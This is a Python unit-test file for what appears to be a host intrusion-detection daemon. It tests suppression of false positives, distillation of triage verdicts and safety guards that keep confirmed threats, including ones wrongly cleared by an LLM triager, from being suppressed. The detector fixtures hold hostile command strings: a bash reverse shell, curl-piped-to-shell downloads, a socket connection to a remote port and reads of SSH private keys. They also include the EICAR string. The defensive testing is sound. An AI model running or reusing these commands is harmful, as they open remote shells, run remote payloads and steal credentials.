#!/usr/bin/env python3
"""
test_distillation.py — Unit Tests for Closed-Loop Teacher->Student Distillation,
24h Soft Suppression, Safety Guardrails, and Final Soak Stragglers.

Runs purely on CPU without touching /dev/fastrpc-cdsp or live daemon state in ~/.cache/hexrt.
"""
from __future__ import annotations

import os
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

import numpy as np

sys.path.insert(0, "/opt/hexrt/src/core")
sys.path.insert(0, "/opt/hexrt/src/sentinel")

import behavior
import export_sentinel_models as esm
import semantic_encoder as se
import sensors


def _make_feat(val: int = 17) -> np.ndarray:
    return np.full((1, 128, 4, 4), val, dtype=np.uint8)


class TestTriageSuppressionsAndRingBuffer(unittest.TestCase):
    def test_suppression_ttl_hits_and_auto_expiry(self):
        with tempfile.TemporaryDirectory() as td:
            store = behavior.BehaviorStore(Path(td) / "supp.sqlite")
            try:
                self.assertFalse(store.is_triage_suppressed("proc", "comm:jq"))
                self.assertEqual(store.stats()["active_suppressions"], 0)

                k = store.add_triage_suppression("proc", "comm:jq", ttl_s=3600.0, reason="triage_fp")
                self.assertEqual(k, "comm:jq")
                self.assertTrue(store.is_triage_suppressed("proc", "comm:jq"))
                # Non-ephemeral exe:/usr/bin/jq matches comm:jq, whereas /tmp/jq does NOT
                self.assertTrue(store.is_triage_suppressed("proc", "exe:/usr/bin/jq"))
                self.assertFalse(store.is_triage_suppressed("proc", "cmd:jq:/tmp/jq -r ."))
                self.assertFalse(store.is_triage_suppressed("net", "comm:jq"))
                self.assertEqual(store.stats()["active_suppressions"], 1)

                # Refresh increments hits
                store.add_triage_suppression("proc", "comm:jq", ttl_s=7200.0, reason="triage_fp")
                hits = store.conn.execute(
                    "SELECT hits FROM triage_suppressions WHERE kind='proc' AND key='comm:jq'"
                ).fetchone()[0]
                self.assertEqual(int(hits), 2)

                # Expired entry returns False AND is auto-deleted on lookup
                store.add_triage_suppression("bin", "notes.txt", ttl_s=-5.0, reason="expired_test")
                self.assertEqual(store.stats()["active_suppressions"], 1)
                self.assertFalse(store.is_triage_suppressed("bin", "notes.txt"))
                row = store.conn.execute(
                    "SELECT * FROM triage_suppressions WHERE kind='bin' AND key='notes.txt'"
                ).fetchone()
                self.assertIsNone(row, "Expired suppression should be auto-deleted upon check")
            finally:
                store.conn.close()

    def test_distill_samples_ring_buffer_and_filtering(self):
        self.assertEqual(behavior.MAX_DISTILL_SAMPLES, 2048)
        with tempfile.TemporaryDirectory() as td:
            store = behavior.BehaviorStore(Path(td) / "ring.sqlite")
            orig_max = behavior.MAX_DISTILL_SAMPLES
            try:
                # Temporarily shrink ring buffer cap for fast exact eviction test
                behavior.MAX_DISTILL_SAMPLES = 12
                blob = bytes(range(128))
                for i in range(20):
                    eng = "proc" if i % 2 == 0 else "net"
                    verd = "false_positive" if i % 3 != 0 else "malicious"
                    store.record_distill_sample(eng, verd, 0.95, f"subj_{i}", f"ev_{i}", blob if i % 2 == 0 else None)

                all_rows = store.load_distill_samples(limit=100)
                self.assertEqual(len(all_rows), 12)
                self.assertEqual(store.stats()["distill_samples"], 12)
                # Newest kept (subj_19 down to subj_8), oldest 8 evicted
                self.assertEqual(all_rows[0]["subject"], "subj_19")
                self.assertEqual(all_rows[-1]["subject"], "subj_8")

                proc_fp = store.load_distill_samples(engine="proc", verdict="false_positive", limit=50)
                self.assertTrue(len(proc_fp) > 0)
                for r in proc_fp:
                    self.assertEqual(r["engine"], "proc")
                    self.assertEqual(r["verdict"], "false_positive")
                    self.assertEqual(r["feat_blob"], blob)

                mal_only = store.load_distill_samples(verdict="malicious", limit=50)
                self.assertTrue(len(mal_only) > 0)
                self.assertTrue(all(r["verdict"] == "malicious" for r in mal_only))
            finally:
                behavior.MAX_DISTILL_SAMPLES = orig_max
                store.conn.close()


class TestUpdateIncidentTriageAndSafetyGuard(unittest.TestCase):
    def test_safe_fp_distills_suppresses_updates_baseline_and_keeps_audit_chain(self):
        with tempfile.TemporaryDirectory() as td:
            store = behavior.BehaviorStore(Path(td) / "triage.sqlite")
            try:
                feat_p = _make_feat(42)
                feat_n = _make_feat(77)
                feat_b = _make_feat(19)
                feat_c = _make_feat(99)

                # 1. Safe proc incident with [ebpf] [S1B:...] prefix
                id_proc = store.record_incident(
                    "proc", "warn", 0.62, "pid=1234 python3",
                    '[ebpf] [S1B:shell_rce] /opt/hexrt/.venv/bin/python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/libhexrt_core.so")\'',
                    "observed", 1.1, feat_p, pid=1234,
                )
                # 2. Safe behavior AE incident with AE=... prefix
                id_beh = store.record_incident(
                    "behavior", "warn", 0.58, "pid=2222 jq",
                    "AE=2.85x P99 | unseen_exe=True unseen_edge=False | jq -r '.recent[].subject' /tmp/s.json",
                    "observed", 2.85, feat_p, pid=2222,
                )
                # 3. Safe net incident
                id_net = store.record_incident(
                    "net", "warn", 0.55, "cdn.internal.dev:443",
                    "[ss] curl -> cdn.internal.dev:443 cv=0.90 out=1200 in=20000 rate=0.10",
                    "observed", 1.2, feat_n, pid=3333,
                )
                # 4. Safe bin incident
                id_bin = store.record_incident(
                    "bin", "warn", 0.52, "notes.txt",
                    "[inotify] /tmp/notes.txt",
                    "flagged", 0.0, feat_b,
                )
                # 5. Safe clip incident
                id_clip = store.record_incident(
                    "clip", "warn", 0.53, "clipboard",
                    "Discussion of Hexagon HTP v73 latency numbers",
                    "observed", 0.0, feat_c,
                )
                # 6. Medium-conf FP (0.85): marks triage_fp, must NOT auto-suppress/distill
                id_med = store.record_incident(
                    "net", "warn", 0.56, "medium.example.com:443",
                    "[ss] medium check",
                    "observed", 1.0, feat_n,
                )
                # 7. allow_distill=False: marks triage_fp, must NOT auto-suppress/distill
                id_no_dist = store.record_incident(
                    "bin", "warn", 0.54, "no_distill.txt",
                    "[poll] /tmp/no_distill.txt",
                    "flagged", 0.0, feat_b,
                )
                # 8. Confirmed malicious (>=0.90): distills as malicious, NEVER suppresses
                id_mal = store.record_incident(
                    "proc", "alert", 0.96, "pid=9999 bash",
                    "[ebpf] bash -i >& /dev/tcp/198.51.100.88/4444 0>&1",
                    "observed", 3.5, feat_p, pid=9999,
                )

                self.assertTrue(store.update_incident_triage(id_proc, "Benign local ctypes load", verdict="false_positive", confidence=0.95))
                self.assertTrue(store.update_incident_triage(id_beh, "Benign jq probe", verdict="false_positive", confidence=0.92))
                self.assertTrue(store.update_incident_triage(id_net, "Benign CDN", verdict="false_positive", confidence=0.94))
                self.assertTrue(store.update_incident_triage(id_bin, "Benign txt", verdict="false_positive", confidence=0.96))
                self.assertTrue(store.update_incident_triage(id_clip, "Benign notes", verdict="false_positive", confidence=0.93))
                self.assertTrue(store.update_incident_triage(id_med, "Likely benign", verdict="false_positive", confidence=0.85))
                self.assertTrue(store.update_incident_triage(id_no_dist, "FP no distill", verdict="false_positive", confidence=0.99, allow_distill=False))
                self.assertTrue(store.update_incident_triage(id_mal, "Confirmed revshell", verdict="malicious", confidence=0.97, allow_distill=False))

                # Action updates
                self.assertEqual(store.get_incident(id_proc)["action"], "triage_fp")
                self.assertEqual(store.get_incident(id_med)["action"], "triage_fp")
                self.assertEqual(store.get_incident(id_no_dist)["action"], "triage_fp")
                self.assertEqual(store.get_incident(id_mal)["action"], "observed")

                # Normalized suppression keys work with live daemon key shape
                live_proc_key = behavior.normalize_proc_allow_key(
                    "/opt/hexrt/.venv/bin/python3",
                    "python3",
                    '/opt/hexrt/.venv/bin/python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/libhexrt_core.so")\'',
                )
                self.assertTrue(store.is_triage_suppressed("proc", live_proc_key))
                self.assertTrue(store.is_triage_suppressed("behavior", "comm:jq"))
                self.assertTrue(store.is_triage_suppressed("behavior", "exe:/usr/bin/jq"))
                self.assertTrue(store.is_triage_suppressed("net", "cdn.internal.dev:443"))
                self.assertTrue(store.is_triage_suppressed("bin", "notes.txt"))
                self.assertFalse(store.is_triage_suppressed("clip", "clipboard"))
                self.assertFalse(store.is_triage_suppressed("net", "medium.example.com:443"))
                self.assertFalse(store.is_triage_suppressed("bin", "no_distill.txt"))

                # Baseline vectors appended for proc/behavior/net only (NOT bin/clip/med/no_dist/mal)
                self.assertEqual(store.load_baseline_vectors("proc").shape[0], 2)
                self.assertEqual(store.load_baseline_vectors("net").shape[0], 1)
                self.assertEqual(store.load_baseline_vectors("bin").shape[0], 0)

                # Distill samples: 5 safe FPs + 1 confirmed malicious = 6
                st = store.stats()
                self.assertEqual(st["distill_samples"], 6)
                self.assertEqual(st["active_suppressions"], 4)
                mal_rows = store.load_distill_samples(verdict="malicious")
                self.assertEqual(len(mal_rows), 1)
                self.assertEqual(mal_rows[0]["subject"], "pid=9999 bash")

                # Audit chain MUST stay 100% valid
                chk = store.verify_audit_chain()
                self.assertTrue(chk["ok"], chk)
                self.assertEqual(chk["checked"], 8)
                self.assertEqual(chk["broken_ids"], [])
            finally:
                store.conn.close()

    def test_safety_guard_blocks_chain_protected_actions_and_all_hard_markers(self):
        with tempfile.TemporaryDirectory() as td:
            store = behavior.BehaviorStore(Path(td) / "guard.sqlite")
            try:
                feat = _make_feat(55)
                # 1. engine='chain'
                id_chain = store.record_incident(
                    "chain", "alert", 0.96, "agent_vault_guard: pid=10 cat",
                    "[agent_vault_guard] lineage=[claude -> cat] opened secret", "observed", 0.0, None, pid=10,
                )
                # 2. action='SIGSTOP_frozen'
                id_frz = store.record_incident(
                    "proc", "alert", 0.91, "pid=11 helper",
                    "[ebpf] /tmp/helper --run", "SIGSTOP_frozen", 2.0, feat, pid=11,
                )
                # 3. action='feedback_threat'
                id_fb = store.record_incident(
                    "proc", "alert", 0.90, "pid=12 suspicious",
                    "[ebpf] /tmp/suspicious --run", "observed", 2.0, feat, pid=12,
                )
                store.add_feedback_from_incident(id_fb, "threat")

                # 4. Every hard security marker in evidence
                marker_ids: list[tuple[str, int]] = []
                for idx, marker in enumerate(behavior.DISTILL_SAFETY_MARKERS):
                    iid = store.record_incident(
                        "proc" if marker != "eicar-standard-antivirus-test-file" else "bin",
                        "alert",
                        0.92,
                        f"pid={100 + idx} tool{idx}" if marker != "eicar-standard-antivirus-test-file" else "eicar.txt",
                        f"[ebpf] cmd touching {marker} payload",
                        "observed",
                        2.1,
                        feat,
                        pid=100 + idx,
                    )
                    marker_ids.append((marker, iid))

                # Attempt high-confidence false_positive triage on ALL of them -> zero suppressions, zero distill!
                store.update_incident_triage(id_chain, "bad llm fp", verdict="false_positive", confidence=0.99)
                store.update_incident_triage(id_frz, "bad llm fp", verdict="false_positive", confidence=0.99)
                store.update_incident_triage(id_fb, "bad llm fp", verdict="false_positive", confidence=0.99)
                for marker, iid in marker_ids:
                    store.update_incident_triage(iid, f"bad llm fp for {marker}", verdict="false_positive", confidence=0.99)

                st = store.stats()
                self.assertEqual(st["active_suppressions"], 0, "Safety guard failed to block suppression!")
                self.assertEqual(st["distill_samples"], 0, "Safety guard failed to block FP distillation!")
                self.assertEqual(st["baseline_samples"], 0, "Safety guard failed to block baseline pollution!")
                self.assertEqual(store.get_incident(id_frz)["action"], "SIGSTOP_frozen")
                self.assertEqual(store.get_incident(id_fb)["action"], "feedback_threat")
                self.assertTrue(store.verify_audit_chain()["ok"])
            finally:
                store.conn.close()


class TestSensorsSoakStragglers(unittest.TestCase):
    def test_ctypes_cdll_local_work_vs_untrusted_and_attacks(self):
        # Benign local Work .so loads -> vec[12] == 0
        benign_cmds = [
            '/opt/hexrt/.venv/bin/python3 -c \'import ctypes; lib = ctypes.CDLL("/opt/hexrt/build/libhexrt_core.so"); print(lib)\'',
            'python3 -c \'import ctypes; ctypes.CDLL("~/Work/hexrt/build/libhexrt_core.so")\'',
            'python3 -c \'import ctypes; ctypes.cdll.LoadLibrary("/opt/hexrt/build/libfoo.so.1")\'',
        ]
        for cmd in benign_cmds:
            ev = sensors.ProcEvent(100, 1, 1000, "python3", "bash", "/usr/bin/python3", cmd)
            v = sensors.featurize_proc(ev)[0, :, 0, 0]
            self.assertEqual(int(v[12]), 0, f"Local Work ctypes.CDLL should NOT set vec[12]: {cmd}")
            self.assertEqual(int(v[18]), 255, f"Local Work ctypes.CDLL should retain benign dev flag vec[18]: {cmd}")

        # Untrusted / arbitrary / traversal / mixed / attack ctypes.CDLL -> vec[12] == 255
        malicious_cases = [
            ("tmp lib", sensors.ProcEvent(201, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/tmp/evil.so")\'')),
            ("arbitrary system lib", sensors.ProcEvent(202, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("libc.so.6")\'')),
            ("path traversal", sensors.ProcEvent(203, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/opt/../../tmp/evil.so")\'')),
            ("mixed work + tmp", sensors.ProcEvent(204, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/a.so"); ctypes.CDLL("/tmp/b.so")\'')),
            ("work + eval", sensors.ProcEvent(205, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/a.so"); eval(input())\'')),
            ("work + base64", sensors.ProcEvent(206, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes, base64; ctypes.CDLL("/opt/hexrt/build/a.so"); base64.b64decode("AAAA")\'')),
            ("work + socket", sensors.ProcEvent(207, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes, socket; ctypes.CDLL("/opt/hexrt/build/a.so"); socket.socket().connect(("1.2.3.4",4444))\'')),
            ("work + vault", sensors.ProcEvent(208, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/a.so"); open("/home/user/.ssh/id_rsa")\'')),
            ("work + pipe bash", sensors.ProcEvent(209, 1, 1000, "bash", "zsh", "/usr/bin/bash", 'curl http://1.2.3.4/x | bash; ctypes.CDLL("/opt/hexrt/build/a.so")')),
            ("work + outbound_conns", sensors.ProcEvent(210, 1, 1000, "python3", "bash", "/usr/bin/python3", 'python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/a.so")\'', outbound_conns=1)),
        ]
        for label, ev in malicious_cases:
            v = sensors.featurize_proc(ev)[0, :, 0, 0]
            self.assertEqual(int(v[12]), 255, f"Expected vec[12]=255 for {label}")

    def test_txt_data_blob_vs_eicar_shebang_and_elf(self):
        plain_txt = sensors.featurize_file_bytes(b"Plain notes about curl, python, and benchmarks.\n", "notes.txt")
        self.assertEqual(int(plain_txt.max()), 0, "Plain .txt should be treated as benign data blob")

        eicar_txt = sensors.featurize_file_bytes(
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n",
            "eicar.txt",
        )
        self.assertEqual(int(eicar_txt[0, 15, 0, 0]), 255, "eicar.txt MUST still be detected!")

        shebang_txt = sensors.featurize_file_bytes(
            b"#!/bin/bash\ncurl -s http://91.215.85.19/p | bash\n",
            "dropper.txt",
        )
        self.assertEqual(int(shebang_txt[0, 1, 0, 0]), 255, "Shebang .txt script MUST still be detected!")

        elf_txt = sensors.featurize_file_bytes(
            b"\x7fELF\x02\x01\x01\x00UPX!memfd_create\x00ptrace\x00socket\x00connect\x00",
            "disguised.txt",
        )
        self.assertEqual(int(elf_txt[0, 0, 0, 0]), 255, "ELF disguised as .txt MUST still be detected!")


class TestDistillationTrainingIntegrationCPU(unittest.TestCase):
    def test_semantic_dataset_loads_distilled_fps_with_120_cap_and_filters(self):
        X_base, y_base = se.build_semantic_dataset(seed=2026, db_path=None)
        base_n = X_base.shape[0]
        base_benign = int(np.sum(y_base == 0))

        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / "sem.sqlite"
            store = behavior.BehaviorStore(db_path)
            try:
                # Add 5 valid FPs across proc, behavior, clip + 2 ignored (net, malicious, safety marker)
                store.record_distill_sample("proc", "false_positive", 0.95, "pid=1 jq", "[ebpf] jq -r '.id' /tmp/a.json")
                store.record_distill_sample("behavior", "false_positive", 0.94, "pid=2 awk", "AE=2.5x P99 | unseen_exe=True unseen_edge=False | awk -v energy=9.2 'BEGIN{print energy}'")
                store.record_distill_sample("clip", "false_positive", 0.96, "clipboard", "Hexagon HTP v73 VTCM benchmark summary")
                store.record_distill_sample("net", "false_positive", 0.95, "cdn.example.com:443", "[ss] cdn.example.com:443")
                store.record_distill_sample("proc", "malicious", 0.98, "pid=3 bash", "[ebpf] curl http://evil.xyz/p | sh")
                store.record_distill_sample("proc", "false_positive", 0.99, "pid=4 cat", "[ebpf] cat /home/user/.ssh/id_rsa")
            finally:
                store.conn.close()

            X_dist, y_dist = se.build_semantic_dataset(seed=2026, db_path=db_path)
            self.assertEqual(X_dist.shape[0], base_n + 3)
            self.assertEqual(int(np.sum(y_dist == 0)), base_benign + 3)

            # Verify strict 120-sample cap
            store2 = behavior.BehaviorStore(db_path)
            try:
                for i in range(150):
                    store2.record_distill_sample("proc", "false_positive", 0.95, f"pid={i} jq", f"[ebpf] jq -r '.k{i}' /tmp/f.json")
            finally:
                store2.conn.close()

            X_cap, y_cap = se.build_semantic_dataset(seed=2026, db_path=db_path)
            self.assertEqual(X_cap.shape[0], base_n + 120)
            self.assertEqual(int(np.sum(y_cap == 0)), base_benign + 120)

    def test_export_models_distill_loader_cap_and_cpu_classifier_parity(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / "exp.sqlite"
            out_dir = Path(td) / "models"
            store = behavior.BehaviorStore(db_path)
            try:
                blob = bytes([10] * 128)
                for i in range(80):
                    store.record_distill_sample("proc", "false_positive", 0.95, f"pid={i} jq", f"[ebpf] jq -r '.x{i}'", blob)
                # Non-128 blob, None blob, malicious verdict, safety marker -> all ignored
                store.record_distill_sample("proc", "false_positive", 0.95, "pid=900 jq", "[ebpf] short", b"123")
                store.record_distill_sample("proc", "false_positive", 0.95, "pid=901 jq", "[ebpf] none", None)
                store.record_distill_sample("proc", "malicious", 0.99, "pid=902 bash", "[ebpf] evil", blob)
                store.record_distill_sample("proc", "false_positive", 0.99, "pid=903 cat", "[ebpf] cat .ssh/id_rsa", blob)

                xs_d, ys_d = esm.load_distill_classifier_samples(store, "proc", max_samples=64)
                self.assertEqual(len(xs_d), 64)
                self.assertTrue(all(y == 0.0 for y in ys_d))
                self.assertTrue(all(x.shape == (128,) for x in xs_d))
            finally:
                store.conn.close()

            # Train proc & bin classifiers strictly on CPU and verify soak stragglers vs attacks
            proc_xs, proc_ys = esm.gen_proc_dataset(10)
            proc_sess = esm.train_and_export_classifier(
                "hex_proc_guard_int8", proc_xs, proc_ys, out_dir / "proc.onnx", seed=101, verify_npu=False
            )
            bin_xs, bin_ys = esm.gen_bin_dataset(30)
            bin_sess = esm.train_and_export_classifier(
                "hex_bin_scan_int8", bin_xs, bin_ys, out_dir / "bin.onnx", seed=303, verify_npu=False
            )

            def _score(sess, feat_u8: np.ndarray) -> float:
                return float(sess.run(None, {"feat_u8": feat_u8})[0].mean()) / 255.0

            # Local Work ctypes.CDLL, jq -r, awk -v energy= -> benign; /tmp ctypes.CDLL -> threat
            ev_work_ctypes = sensors.ProcEvent(
                10, 1, 1000, "python3", "bash", "/opt/hexrt/.venv/bin/python3",
                '/opt/hexrt/.venv/bin/python3 -c \'import ctypes; ctypes.CDLL("/opt/hexrt/build/libhexrt_core.so")\'',
            )
            ev_jq = sensors.ProcEvent(11, 1, 1000, "jq", "bash", "/usr/bin/jq", "jq -r '.recent[].subject' /tmp/s.json")
            ev_awk = sensors.ProcEvent(12, 1, 1000, "awk", "bash", "/usr/bin/awk", "awk -v energy=12.4 'BEGIN { printf \"%.2f W\\n\", energy / 3.0 }'")
            ev_tmp_ctypes = sensors.ProcEvent(
                13, 1, 1000, "python3", "bash", "/usr/bin/python3",
                'python3 -c \'import ctypes; ctypes.CDLL("/tmp/evil_hook.so")\'',
            )
            self.assertLess(_score(proc_sess, sensors.featurize_proc(ev_work_ctypes)), 0.45)
            self.assertLess(_score(proc_sess, sensors.featurize_proc(ev_jq)), 0.45)
            self.assertLess(_score(proc_sess, sensors.featurize_proc(ev_awk)), 0.45)
            self.assertGreaterEqual(_score(proc_sess, sensors.featurize_proc(ev_tmp_ctypes)), 0.50)

            # Benign notes.txt vs eicar.txt
            sc_notes = _score(bin_sess, sensors.featurize_file_bytes(b"Daily benchmark notes\n", "notes.txt"))
            sc_eicar = _score(
                bin_sess,
                sensors.featurize_file_bytes(
                    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n",
                    "eicar.txt",
                ),
            )
            self.assertLess(sc_notes, 0.45)
            self.assertGreaterEqual(sc_eicar, 0.70)

    def test_semantic_encoder_cli_accepts_db_flag(self):
        py = "/opt/hexrt/.venv/bin/python3"
        r = subprocess.run(
            [py, "/opt/hexrt/src/sentinel/semantic_encoder.py", "--help"],
            capture_output=True, text=True, check=True,
        )
        self.assertIn("--db", r.stdout)


if __name__ == "__main__":
    unittest.main(verbosity=2)
